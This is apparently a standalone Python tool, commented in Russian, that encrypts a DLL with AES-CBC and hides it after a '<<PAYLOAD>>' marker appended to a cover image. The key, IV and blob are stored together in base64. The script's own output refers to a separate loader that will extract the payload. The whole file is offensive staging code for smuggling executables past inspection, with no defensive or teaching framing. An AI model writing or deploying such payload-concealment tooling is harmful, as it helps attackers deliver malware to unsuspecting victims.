#!/usr/bin/env python3
import os
import sys
import json
import base64
import argparse
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

def main():
    parser = argparse.ArgumentParser(description="Encrypts a DLL file and hides it in an image via AES-CBC.")
    parser.add_argument("input_dll", help="Path to the DLL file")
    parser.add_argument("input_img", help="Path to the cover image (png/jpg)")
    parser.add_argument("output_img", help="Path to save the output image")
    args = parser.parse_args()

    # 1. Читаем DLL как бинарные байты
    if not os.path.exists(args.input_dll):
        print(f"[-] File not found: {args.input_dll}")
        sys.exit(1)
    
    with open(args.input_dll, "rb") as f:
        dll_bytes = f.read()

    if not dll_bytes:
        print("[-] DLL file is empty")
        sys.exit(1)

    # 2. Шифруем AES-CBC
    aes_key = os.urandom(32)
    aes_iv  = os.urandom(16)
    cipher  = AES.new(aes_key, AES.MODE_CBC, aes_iv)
    encrypted = cipher.encrypt(pad(dll_bytes, AES.block_size))

    # 3. Формируем JSON с ключами и блобом
    payload = {
        "key": base64.b64encode(aes_key).decode('ascii'),
        "iv":  base64.b64encode(aes_iv).decode('ascii'),
        "blob": base64.b64encode(encrypted).decode('ascii')
    }
    
    # Кодируем JSON в Base64, чтобы не было проблем с байтами
    b64_payload = base64.b64encode(json.dumps(payload).encode('utf-8')).decode('ascii')

    # 4. Читаем картинку
    if not os.path.exists(args.input_img):
        print(f"[-] File not found: {args.input_img}")
        sys.exit(1)

    with open(args.input_img, "rb") as f:
        img_data = f.read()

    # 5. Дописываем маркер и наш Base64-блоб в конец картинки
    marker = b"<<PAYLOAD>>"
    output_data = img_data + marker + b64_payload.encode('ascii')

    # 6. Сохраняем результат
    with open(args.output_img, "wb") as f:
        f.write(output_data)

    print(f"[+] Success!")
    print(f"    DLL size: {len(dll_bytes)} bytes")
    print(f"    Encrypted size: {len(encrypted)} bytes")
    print(f"    Payload B64 size: {len(b64_payload)} chars")
    print(f"    Output image: {args.output_img}")
    print(f"\n[!] The loader will extract data starting after the marker: {marker.decode()}")

if __name__ == "__main__":
    main()
